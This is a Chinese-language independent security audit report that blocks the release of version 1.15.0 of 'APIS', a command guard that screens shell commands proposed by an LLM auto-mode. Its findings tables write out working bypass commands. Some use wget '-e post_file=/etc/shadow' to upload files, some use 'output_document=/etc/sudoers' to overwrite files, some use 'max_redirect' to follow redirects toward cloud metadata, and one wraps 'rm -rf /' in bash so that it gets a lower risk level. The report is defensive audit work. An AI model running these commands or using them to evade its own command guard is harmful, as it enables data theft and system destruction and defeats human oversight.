# APIS v1.15.0 Round 3 独立终审复核与最终发版签发报告

## 1. 执行摘要与最终签发裁决

| 项目 | 内容 |
| --- | --- |
| 审计对象 | APIS v1.15.0 Round 2 修复提交及其回归测试 |
| 代码基线 | `ca87788..HEAD`，`HEAD = d2aa9ac`（`fix(security): remediate v1.15.0 R2 audit findings (R2-01..R2-06)`） |
| 审计日期 | 2026-12-30（Asia/Shanghai） |
| 审计角色 | 外部独立零信任红队安全审计师（Round 3 终审 + 发版签发） |
| 审计范围 | R2-01～R2-06、H-02/H-03/H-04/H-06/L-02 终态；`layer0.go`/`l1.go`/`l3.go`/`orchestrator.go` 与设计文档；独立探针、真实工具行为、并发线性化与全部门禁 |
| 工具基线 | Go 1.27.5（windows/amd64）；GNU bash 5.3.20；GNU Wget 1.25.0（WSL）；Python 3.14.10/3.14.11 |
| 工作树 | 独立探针、临时测试与临时 Wget/Bash 脚本均已删除；最终仅新增本报告 |
| **最终签发裁决** | **BLOCK — 阻断发版** |

> **签发结论：BLOCK。**
>
> Round 2 的 R2-01、R2-02、R2-03、R2-04、R2-06 已关闭；R2-05 仍为 **PARTIALLY CLOSED**。但本轮独立红队发现 **R3-01（High）**：GNU Wget 的 `-e/--execute` 可设置 `max_redirect`、`post_file`、`output_document`，`WGETRC` 亦可注入同义配置，而 Guard 对相关命令均给出 `Layer0HardBlocked=false, LLMReviewEligible=true`。真实 Wget 1.25.0 已复现 302 重定向跟随、`/etc/hostname` 文件上传与 `output_document` 写盘能力；Guard 对后两者同样未做 Layer 0 敏感路径/外传拦截，直接重开 H-02/H-03/H-04 与 R2-05。
>
> 另发现 **R3-02（Medium）**：动态 Shell 选项位于静态 `-c` 之前时，`checkL3NestedShell` 提前 `break`，导致 `rm -rf /` 被降级为 L2 NoAuto，绕过 L3 `ConfirmHighRisk` 强确认；该场景仍被 Layer 0 拦截，不会被自动批准。
>
> 六项门禁均已通过，但自动化门禁未覆盖上述 `wget -e/--execute` 与动态 Shell 选项边界。存在未关闭 High，当前不具备发版条件。

### 1.1 核销统计

- Round 2 六项：**5 项 CLOSED、1 项 PARTIALLY CLOSED、0 项 OPEN**。
  - CLOSED：R2-01、R2-02、R2-03、R2-04、R2-06。
  - PARTIALLY CLOSED：R2-05（被 R3-01 的 `wget -e/--execute` 配置覆盖重新打开）。
- Round 1 遗留五项：**2 项 CLOSED、3 项 PARTIALLY CLOSED、0 项 OPEN**。
  - CLOSED：H-06、L-02。
  - PARTIALLY CLOSED：H-02、H-03、H-04（共同受 R3-01 影响）。
- 本轮新增：**R3-01 High、R3-02 Medium**。

---

## 2. 终态核销矩阵

### 2.1 Round 2 六项发现

| 编号 | 终态 | 关键源码/测试证据 | 独立复核结论 |
| --- | --- | --- | --- |
| **R2-01** | **CLOSED** | `internal/server/guard/layer0.go:844-895`（`eval` 与嵌套 Shell `-c` 无条件拦截）；`internal/server/guard/security_r2_audit_test.go`（R2-01 回归）；`internal/guard/l3/l3.go:2349-2415`（L3 嵌套脚本递归） | 独立探针覆盖全部 10 组原始 PoC、`bash --norc -l -c`、`bash -lc`、`sh -eu -c`、`busybox sh -c`、`env/sudo/command bash -c`，两档均为 `Layer0HardBlocked=true, LLMReviewEligible=false`；`bash -c 'rm -rf /'`、`eval 'rm -rf /'` 保持 L3。用户列出的 R2-01 载荷已全部关闭；动态 Shell 选项导致 L3 降级属独立的 R3-02。 |
| **R2-02** | **CLOSED** | `internal/guard/l3/ast.go:572-582`（3 字符起前缀）；`internal/guard/l3/l3.go:2958-2972`（`IsSedInPlaceLongOpt`）；`internal/server/guard/layer0.go:944-1063,1547-1613,2763-3138`（tar/git/rsync/sed/curl/wget 前缀规则） | 独立探针验证 `sed --i`、`sed --i.bak`、`sed --e=`、`sed --f=`、`git --u=`/`--up=`、`tar --use=`、`gawk --lo=`、`rsync --rsh`、`wget --post-f` 均在 Layer 0 或 L3 NoAuto 硬拦截，两档一致。完整合法选项 `tar --create`、`git --quiet`、`sed --regexp-extended`、`curl --head`、无 `@file` 的 `--data`、含 `k=v` 的 `--cookie`、`--header` 与普通 `-A`/`-H` 参数均未被 Layer 0 误杀。H-03 的残余 `wget -e post_file` 属另一语法入口（R3-01），不否定本项前缀根因已关闭。 |
| **R2-03** | **CLOSED** | `internal/server/guard/layer0.go:405-493`（CDPATH/HOME/PWD/OLDPWD 赋值污点、`env -i`/`env CDPATH`）；`:493-578`（wrapper 解包、CWD 传播与 unknown fail-closed） | 独立探针验证 `command cd`、`builtin cd`、`exec cd`、`CDPATH=/ cd etc`、`eval 'cd /etc'`、`export CDPATH=/`、`env -i`、`env CDPATH=/`，以及随后 `cp`/`sed -i` 相对敏感写入，两档全部 Layer 0 硬拦截；安全对照 `cd /tmp && cp /tmp/a b.txt` 保持 L2 灰区。 |
| **R2-04** | **CLOSED** | `internal/server/ai/orchestrator.go:1406-1605`（Enable/Disable 获取 `autoModeLocks -> scopeLocks` 写锁）；`:4166-4304`（懒过期与定时过期获取 scope 写锁）；`:3676-3839`（最终门禁至 `CommandExecutions.Create`/`DispatchCommand` 持续持 `scopeMu.RLock`）；`internal/server/ai/security_r2_audit_test.go:65-204,211-396`（R2-04 回归） | 独立双 goroutine 探针通过：在 `CommandExecutions.Create`（`Status=running`）钩子内启动 `DisableAutoMode`，200ms 内禁用未返回；`DispatchCommand` 完成后禁用才返回，随后确认 SQLite 已禁用。禁用先取得 `scopeMu.Lock()` 时 `dispatch=0`。独立并发测试在 `-race -count=5` 下稳定通过。四个自动模式函数均在释放锁后 `o.emit`，锁内无 LLM HTTP 外呼；实际获取的是 `autoModeLocks -> scopeLocks -> o.mu -> autoReviewer.mu` 的一致子序或释放后再取下一级，未发现反向锁序或环。 |
| **R2-05** | **PARTIALLY CLOSED** | `internal/server/guard/layer0.go:2763-3006`（curl 重定向）；`:3008-3138`（wget 默认重定向与 `--max-redirect=0` 状态机）；`internal/server/guard/l1.go:1066-1120`（L1 移除 `-L/--location`） | 用户列出的 `curl -s -L`、`--location`、`-sSL`、`-sSLI`、`-fL` 均 Layer 0 硬拦截；`-sLO` 仍优先返回 `EXFIL_FLAG_BLOCK`；未带 `--max-redirect=0`、`--max-r=5` 覆盖、后置 `--max-redirect=5`、`--max-redirect="$N"` 动态覆盖的 wget 均硬拦截；精确静态 `--max-redirect=0` 且仅 stdout 的 wget 可进入灰区。**但 `wget -e max_redirect=5`、`wget --execute=max_redirect=5` 及 `WGETRC` 配置覆盖未被建模，真实 Wget 会重新跟随 302，详见 R3-01。** |
| **R2-06** | **CLOSED** | `docs/designs/design-smart-auto-mode.md:50`（已改为“受限服务启停、安全 `&&` 链、`docker compose` 既有容器受限操作、日志回收等”）；同文档 `:113,123` 与 `docs/designs/design-smart-auto-mode.md` §3.2 的 curl 移除描述 | 摘要表已与 §3.2 及实现一致，不再包含“健康检查 `curl` 等”属于 Layer 1B 的表述。 |

### 2.2 Round 1 遗留五项

| 编号 | 终态 | 本轮证据 | 结论 |
| --- | --- | --- | --- |
| **H-02** | **PARTIALLY CLOSED** | R2-01/R2-02/R2-03 的写目标边界已关闭；但 `wget --max-redirect=0 -e output_document=/etc/sudoers ...` 与 `WGETRC` 的 `output_document` 绕过 Layer 0 敏感写目标，进入 LLM 灰区（R3-01） | 敏感写目标解析本身已修复，wget 配置覆盖入口仍未封堵。 |
| **H-03** | **PARTIALLY CLOSED** | R2-01 嵌套 Shell/`eval`、R2-02 前缀匹配、R2-03 CWD 漂移均已关闭；但 `wget --max-redirect=0 -qO- -e post_file=/etc/hostname ...` 真实上传本地文件，Guard 仍为 `Layer0HardBlocked=false, LLMReviewEligible=true`（R3-01） | 原列载荷关闭，等价 wgetrc 入口仍可外传。 |
| **H-04** | **PARTIALLY CLOSED** | curl `-L`/wget 默认重定向已关闭；但 `wget --max-redirect=0 -e max_redirect=5` 真实重新跟随 302，Guard 仍为 L2 灰区（R3-01）；R3-02 另导致 L3 脚本定级降级 | 云元数据重定向硬拦截仍可被 wget 配置覆盖。 |
| **H-06** | **CLOSED** | R2-04 的 `scopeLocks` 写锁与最终派发读锁线性化；独立并发测试及 `-race -count=5` 通过 | 禁用/启用/到期与最终派发已建立共同线性化点，禁用先返回后不再派发。 |
| **L-02** | **CLOSED** | R2-06 修复 `docs/designs/design-smart-auto-mode.md:50`；R1 的 8/5 段管道上限与 §3.2 已一致 | 设计文档与实现对齐。 |

### 2.3 轻量复核

- **curl 短参跳过逻辑**：`-A "Mozilla-L"`、`-H "X-Lab: 1 -L"`、`-AMozillaL`、`-H 'X-Lab: 1'` 均未被误判为 `-L`；`-sSL`、`-fL`、`-sSLI` 仍稳定命中重定向硬拦截；`-sLO` 保留 `EXFIL_FLAG_BLOCK` 更高优先级。
- **零 regexp 替代**：`git grep -nE '"regexp"|regexp\.' -- internal/server/guard/ internal/guard/` 零命中（exit 1），无 `regexp` 包导入或调用；原始 `git grep -n "regexp"` 的 4 行均为 grep/sed 选项字面量及测试文本。
- **变更边界**：`ca87788..HEAD` 的生产变更为 `internal/server/guard/layer0.go`、`l1.go`、`internal/guard/l3/l3.go`、`internal/server/ai/orchestrator.go` 及设计文档；`web/`、`internal/agent/relay/`、`internal/server/hub/` 均无变更。

---

## 3. 新增发现清单

### R3-01（High）— `wget -e/--execute` 与 `WGETRC` 配置覆盖绕过 Layer 0 外传、写盘与重定向基线

- **位置**：`internal/server/guard/layer0.go:3008-3138`（`checkLayer0WgetExfil`）；`:3009-3012`（`wgetValShort` 未包含值短参 `e`）；`:3063-3079`（只识别 `--post-file`/`--output-file` 等长选项，未识别 `--execute`）；`:3081-3100`（`--max-redirect` 状态机未处理 wgetrc 配置覆盖）。
- **成因**：GNU Wget 的 `-e COMMAND`/`--execute=COMMAND` 可按 `.wgetrc` 语法设置任意配置项，包括与危险长选项等价的 `max_redirect`、`post_file`、`output_document`。Guard 将 `-e` 后参数当作普通位置参数，既未把 `e` 纳入 `wgetValShort`，也未在长选项分支识别 `--execute`，更未对 `WGETRC` 赋值/导出做 fail-closed；`--max-redirect=0` 只按参数顺序比较显式 `--max-*`，因此后置 `-e max_redirect=5` 会真实覆盖。
- **Guard 探针**（`EvaluateForAutoMode`，`smart_readonly` 与 `smart_ops` 一致）：

| 命令 | Guard 结果 | 真实 GNU Wget 1.25.0 行为 |
| --- | --- | --- |
| `wget --max-redirect=0 -qO- -e post_file=/etc/hostname http://127.0.0.1:18082/echo` | `L2, Layer0HardBlocked=false, LLMReviewEligible=true, NOT_IN_STATIC_ALLOWLIST` | 以 POST 上传 `/etc/hostname` 内容；本地 HTTP 服务收到 11 字节请求体，退出码 0 |
| `wget --max-redirect=0 -q -e output_document=/tmp/zz_r3_wget_out http://127.0.0.1:18082/target` | 同上 | 成功写入 `/tmp/zz_r3_wget_out`，内容为目标响应体，退出码 0 |
| `wget --max-redirect=0 -e max_redirect=5 -qO- http://127.0.0.1:18081/redirect` | 同上 | 重新跟随 302 到 `/target`，输出 `R3_WGET_REDIRECT_FOLLOWED`，退出码 0；基线无 `-e` 时 `EXIT=8`（不跟随） |
| `wget --max-redirect=0 --execute=max_redirect=5 -qO- http://127.0.0.1:18081/redirect` | 同上 | 同样重新跟随 302；反向顺序 `-e max_redirect=5 --max-redirect=0` 不跟随，证明为后者覆盖 |
| `WGETRC=/tmp/zz_wgetrc wget --max-redirect=0 -qO- http://127.0.0.1:18082/echo` | `L2, Layer0HardBlocked=false, LLMReviewEligible=true, L2_ENV_ASSIGNMENT` | 将 `post_file = /etc/hostname` 写入 wgetrc 后真实上传 11 字节文件内容；`output_document` 亦成功写盘 |

> Guard 同样对 `-e output_document=/etc/sudoers`、`--execute=post_file=/etc/shadow` 返回 `Layer0HardBlocked=false, LLMReviewEligible=true`；为避免影响审计主机，敏感目标的写盘/上传仅做 Guard 探针验证，实际 Wget 行为使用 `/tmp` 目标与 `/etc/hostname` 读取验证。

- **影响**：直接破坏“敏感系统写入/本地文件外传/云元数据重定向在 Layer 0 永不进入 LLM”的契约，重开 H-02、H-03、H-04 与 R2-05。在 `smart_ops` 下，LLM 对看似普通 wget 的误判或提示词注入即可导致 `/etc/hostname`、`/etc/shadow` 上传，或用远端内容覆盖敏感路径，或经 302 访问 IMDS。
- **修复建议**：对 `wget` 任何形式的 `-e`/`--execute`（含 `-eCOMMAND` 紧贴、短参簇）及 `WGETRC` 赋值/导出在 Layer 0 无条件硬拦截；在无法完整建模 wgetrc 优先级前，不得把带这些入口的 wget 送入灰区。补充上述五种命令及 `-e max_redirect=5` 与 `--max-redirect=0` 双向顺序的回归测试。

### R3-02（Medium）— 动态 Shell 选项位于静态 `-c` 之前时，L3 灾难脚本被降级为 L2 NoAuto

- **位置**：`internal/guard/l3/l3.go:2349-2415`（`checkL3NestedShell` 在 `args[i].HasParamExp || HasDynamic` 时直接 `break`，`sawC` 保持 false，随后按“脚本文件/进程替换” `markNoAuto`）；`internal/server/guard/layer0.go:844-895`（同样提前 `break`，依赖 L3 NoAuto 兜底）。
- **成因**：`checkL3NestedShell` 尚未扫描到后面的静态 `-c` 时，先遇到动态选项参数就退出循环；`checkL3Script` 未被执行，因此静态嵌套的 `rm -rf /` 只进入 L2 NoAuto。Layer 0 兜底会将其标为 `Layer0HardBlocked=true, LLMReviewEligible=false`，但 `Level` 不是 L3。
- **独立探针**：

| 命令 | Guard 结果 | 行为证据 |
| --- | --- | --- |
| `OPTS=-x; bash "$OPTS" -c 'rm -rf /'` | `L2, Layer0HardBlocked=true, LLMReviewEligible=false, code=NO_AUTO_INLINE_INTERPRETER, rule=L2_NO_AUTO_INLINE_INTERPRETER` | GNU bash 5.3.20 实测 `OPTS=-x; bash "$OPTS" -c 'echo ...'` 会按 `-c` 执行脚本（打印 marker，退出码 0） |
| `bash -x -c 'rm -rf /'` | `L3, L3_HARD_BLOCK, rule=L3_RM_PROTECTED_PATH` | 对照组，直接静态 `-c` 仍正确 L3 |

- **影响**：虽不会被自动批准，但 L3 与 L2 的人工审批要求不同。`internal/server/ai/orchestrator.go:2418-2428` 仅在 `RiskLevelL3` 时强制 `ConfirmHighRisk`；L2 审批可不带该确认，从而绕过 L3 绝对红线强确认。
- **修复建议**：遇到动态参数时不要直接放弃扫描；继续检查后续静态参数中的 `-c` 并递归 `checkL3Script`。若无法证明脚本不是灾难性载荷，应 fail-closed 到 L3（或至少 L3 等价强确认），不得仅标记 L2 NoAuto。补充动态选项、短参簇与 L3 载荷组合的回归测试。

---

## 4. 门禁复跑结果

### 4.1 用户指定门禁

| 门禁命令 | 结果 | 说明 |
| --- | --- | --- |
| `CGO_ENABLED=0 go build ./...` | **PASS** | exit 0，无输出 |
| `CGO_ENABLED=0 go test -run=^$ ./...` | **PASS** | 全部包测试编译通过，exit 0 |
| `go test -race -count=1 ./internal/server/guard ./internal/guard/l3 ./internal/server/ai ./internal/server/api` | **PASS** | exit 0；guard 2.534s、l3 1.710s、ai 219.349s、api 372.997s |
| `git grep -n "regexp" -- internal/server/guard/ internal/guard/` | **PASS（无 regexp 包导入/调用）** | 4 行命中均为字符串/测试文本：`l1.go:2425`（`--word-regexp`）、`l1.go:2437`（`--regexp`）、`security_r2_audit_test.go:91,162`（注释与测试命令）。另行执行 `git grep -nE '"regexp"\|regexp\.'` 零命中（exit 1） |
| `git grep -nE 'dangerouslySetInnerHTML[[:space:]]*[=:]' -- web/src/` | **PASS** | 零命中，exit 1 |
| `python3 -m py_compile tests/e2e/scripts/verify-s3-auto-mode.py` | **PASS** | Windows PATH 无 `python3`；通过 WSL Python 3.14.10 执行同一命令 exit 0；Windows `python` 3.14.11 亦 exit 0。临时 `__pycache__` 已清理 |

### 4.2 独立复核补充

- **独立 Guard 探针**：82 条命令 × 两档（164 次评估），覆盖全部 R2-01/R2-02/R2-03/R2-05 原始载荷、合法对照及 wget/Bash 新边界；除已列 R3-01/R3-02 外，其余断言全部通过。
- **独立并发探针**：`TestZZR3_R2_04_DisableMustWaitForDispatchCriticalSection`、`TestZZR3_R2_04_DisableWinningLockYieldsZeroDispatch` 在 `-race` 下通过；并发切换测试 `-race -count=5` 连续通过。
- **真实工具复现**：WSL GNU Wget 1.25.0 本地 302/echo 服务复现 R3-01；GNU bash 5.3.20 脚本复现 R3-02；临时服务、脚本、测试及临时 `__pycache__` 均已删除。
- **R2 自带回归**：`TestR2_01_*`、`TestR2_02_*`、`TestR2_03_*`、`TestR2_05_*`、`TestR2_04_*` 全部通过；其覆盖范围未包含本报告 R3-01/R3-02 变体。

### 4.3 最终签发表态

**BLOCK。** R2-05 仅部分关闭，H-02/H-03/H-04 仍受 R3-01 影响；在封堵 `wget -e/--execute` 与 `WGETRC` 配置覆盖、修复 R3-02 的 L3 定级降级并补齐对应回归测试前，不应签发 v1.15.0。
